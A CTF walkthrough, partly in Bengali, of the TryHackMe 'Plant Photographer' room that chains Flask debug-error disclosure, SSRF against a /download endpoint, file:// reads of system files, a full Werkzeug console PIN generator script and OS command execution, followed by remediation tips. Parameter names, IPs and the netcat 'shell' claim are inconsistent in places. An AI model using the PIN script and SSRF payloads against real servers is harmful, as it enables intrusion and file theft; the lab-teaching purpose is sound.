
# 🌿 TryHackMe: Plant Photographer – Walkthrough & Writeup

## 📋 Room Information

- **Platform:** TryHackMe
- **Room Name:** Plant Photographer
- **Difficulty:** Hard
- **Category / Domain:** Web Exploitation / SSRF / Remote Code Execution (RCE)
- **Author:** MD.SYFUL HAQUE
- **Tools Used:** `Nmap`, `cURL` / `Burp Suite`, `FFUF` / `Gobuster`, `Python` (Werkzeug Console PIN Generator)


## 📋 Executive Summary

A botanist and photographer has built a website from scratch to showcase a portfolio of images featuring rare plants. Our task is to conduct a security audit of the application, identify backend vulnerabilities, and retrieve the flags hidden within the system.


---

## 🛠️ Methodology & Attack Chain

1. **Reconnaissance & Enumeration:** Discovering hidden endpoints through port scanning and directory brute-forcing.
2. **Error-Based Information Disclosure:** Extracting API keys and file paths from debug errors by sending incorrect parameters to the `/download` endpoint.
3. **SSRF & Arbitrary File Read:** Reading local files by utilizing the `file://` protocol and a URL-encoded fragment (`%23`).
4. **Werkzeug Debug PIN Generation & RCE:** Generating a Werkzeug PIN by collecting system information (MAC address, Machine ID, path) to achieve Remote Code Execution (RCE).

---

## 🔍 1. Reconnaissance & Enumeration

### Port Scanning

First, `nmap` is used to identify the open ports and services on the target machine:

```bash
nmap -sS -sV -sC -vv -T5 10.16.64.80 -oN Scane.txt -A
```

**Findings:**

> 22/tcp open  ssh     syn-ack ttl 62 OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)

> 80/tcp open  http    syn-ack ttl 61 Werkzeug httpd 0.16.0 (Python 3.10.7)



### Directory Enumeration

`gobuster` or `ffuf` are run to discover hidden paths in a web application:

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/SecLists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt -t 50
```

**Discovered Endpoints:**

* `/admin` — Accessible only from `localhost`.
* `/console` — Werkzeug Interactive Debugger (protected by a PIN).
* `/download` — File download feature.

---

## 💥 2. Error Disclosure & Flag 1

When analyzing parameters at the `/download` endpoint (for instance, by providing invalid input for the `url` or `file` parameters), the application displays a detailed traceback error because Flask's debug mode is enabled.

Start Netcat

```bash
nc -lvnp 1234
```
Perameter

> You can see the perameter go to inspect(Q) of website page and click the Downloads options of website page and refresh the inspect(Q) then you will see the perameter

Http Visit

```bash
http://10.48.177.46/download?server=192.168.128.231:1234&id=75482342
```
> When you run this perameter on url you will get access shell in netcat and also saw first flag

**Key Findings from Traceback:**

The source code path and structure of the application are exposed.

An **API Key** for communicating with the internal storage service, as well as **Flag 1**, are discovered.

> **Flag 1:** `THM{**************}`
---

## 🌐 3. SSRF Exploitation & Flag 2

The `/download` endpoint fetches a user-supplied URL from the backend, which creates a **Server-Side Request Forgery (SSRF)** vulnerability. This makes it possible to access the `/admin` page—which is restricted to localhost—through this vulnerability.


When you run this perameter on url a picture will be download and you will get 2nd flag on picture

```bash
http://10.48.177.46/download?server=localhost:8087/admin?&id=123
```

The response contains information about the admin panel as well as **Flag 2**.

> **Flag 2:** `THM{***************}`


---

## 📂 4. Local File Read via `file://` & Fragment Bypass

ব্যাকএন্ড কোডে নির্দিষ্ট এক্সটেনশন বা পাথ কনক্যাটেনেশন বাইপাস করার জন্য URL-encoded হ্যাশ/ফ্র্যাগমেন্ট (`%23`) এবং `file://` প্রোটোকল ব্যবহার করে আর্বিট্রারি লোকাল ফাইল রিড (LFI) করা হয়:

```bash
curl "http://<TARGET_IP>/download?url=file:///etc/passwd%23"
```

### Gathering Data for Werkzeug PIN
`/console` আনলক করার জন্য প্রয়োজনীয় সিস্টেম ভেরিয়েবলগুলো একই পদ্ধতিতে সংগ্রহ করা হয়:

1. **Username:** `/etc/passwd` এবং `/proc/self/environ` থেকে প্রাপ্ত।
2. **Module Name:** `flask.app`
3. **App Name:** `Flask`
4. **Flask `app.py` Path:** এরর ট্রেসব্যাক থেকে প্রাপ্ত (যেমন: `/usr/local/lib/python3.10/site-packages/flask/app.py`)।
5. **Network Interface & MAC Address:**
   * ইন্টারফেস নাম: `file:///proc/net/arp%23` (যেমন: `eth0`)
   * MAC Address: `file:///sys/class/net/eth0/address%23` (Hex থেকে Decimal-এ রূপান্তরিত)।
6. **Machine ID:** `file:///etc/machine-id%23` এবং `file:///proc/sys/kernel/random/boot_id%23` থেকে প্রাপ্ত।

![Local File Read](PoC/05_lfi_files.png)

---

## 🔓 5. Werkzeug Console PIN Bypass & RCE (Flag 3)

Werkzeug 0.16.0 ভার্সনে PIN জেনারেশনের জন্য **MD5** হ্যাশিং অ্যালগরিদম ব্যবহৃত হয়। সংগৃহীত তথ্যগুলো দিয়ে নিচের পাইথন স্ক্রিপ্টের মাধ্যমে সঠিক PIN জেনারেট করা হয়:

```python
import hashlib
from itertools import chain

probably_public_bits = [
    '<USERNAME>',  # e.g., jay
    'flask.app',
    'Flask',
    '<PATH_TO_FLASK_APP_PY>'
]

private_bits = [
    '<MAC_ADDRESS_DECIMAL>',  # e.g., str(int('02:42:ac:11:00:02'.replace(':', ''), 16))
    '<MACHINE_ID>'
]

h = hashlib.md5()
for bit in chain(probably_public_bits, private_bits):
    if not bit:
        continue
    if isinstance(bit, str):
        bit = bit.encode('utf-8')
    h.update(bit)
h.update(b'cookiesalt')

cookie_name = '__wzd' + h.hexdigest()[:20]

num = None
if num is None:
    h.update(b'pinsalt')
    num = ('%09d' % int(h.hexdigest(), 16))[:9]

rv = None
if rv is None:
    for group_size in 5, 4, 3:
        if len(num) % group_size == 0:
            rv = '-'.join(num[x:x + group_size].rjust(group_size, '0')
                          for x in range(0, len(num), group_size))
            break
    else:
        rv = num

print(f"Generated PIN: {rv}")
```

### Achieving Remote Code Execution
1. `http://<TARGET_IP>/console` এ গিয়ে জেনারেট করা PIN ইনপুট দেওয়া হয়।
2. ইন্টারঅ্যাক্টিভ পাইথন শেল আনলক হওয়ার পর OS কমান্ড এক্সিকিউট করে চূড়ান্ত ফ্ল্যাগ সংগ্রহ করা হয়:

```python
import os
print(os.popen('id; ls -la; cat /root/flag.txt').read())
```

> **Flag 3:** `THM{REDACTED}`

![Werkzeug RCE](PoC/06_werkzeug_rce.png)

---

## 🛡️ Remediation & Security Recommendations

* **Disable Debug Mode in Production:** প্রোডাকশন এনভায়রনমেন্টে কখনোই Flask-এর `debug=True` চালু রাখা উচিত নয়।
* **Input Validation & Allowlisting (SSRF Mitigation):** ইউজারের ইনপুট করা URL-এ `file://`, `gopher://` ইত্যাদি স্কিম ব্লক করতে হবে এবং শুধুমাত্র অনুমোদিত ডোমেইন/IP Allowlist করতে হবে।
* **Strict Path Sanitization:** ফাইল ডাউনলোডের ক্ষেত্রে ইউজার ইনপুট সরাসরি ফাইল পাথ বা URL-এ যুক্ত না করে নিরাপদ ম্যাপিং ব্যবহার করতে হবে।

---

## 👤 Author
* **Author:** [Your Name / Handle]
* **Certifications:** CCNA | MTCNA
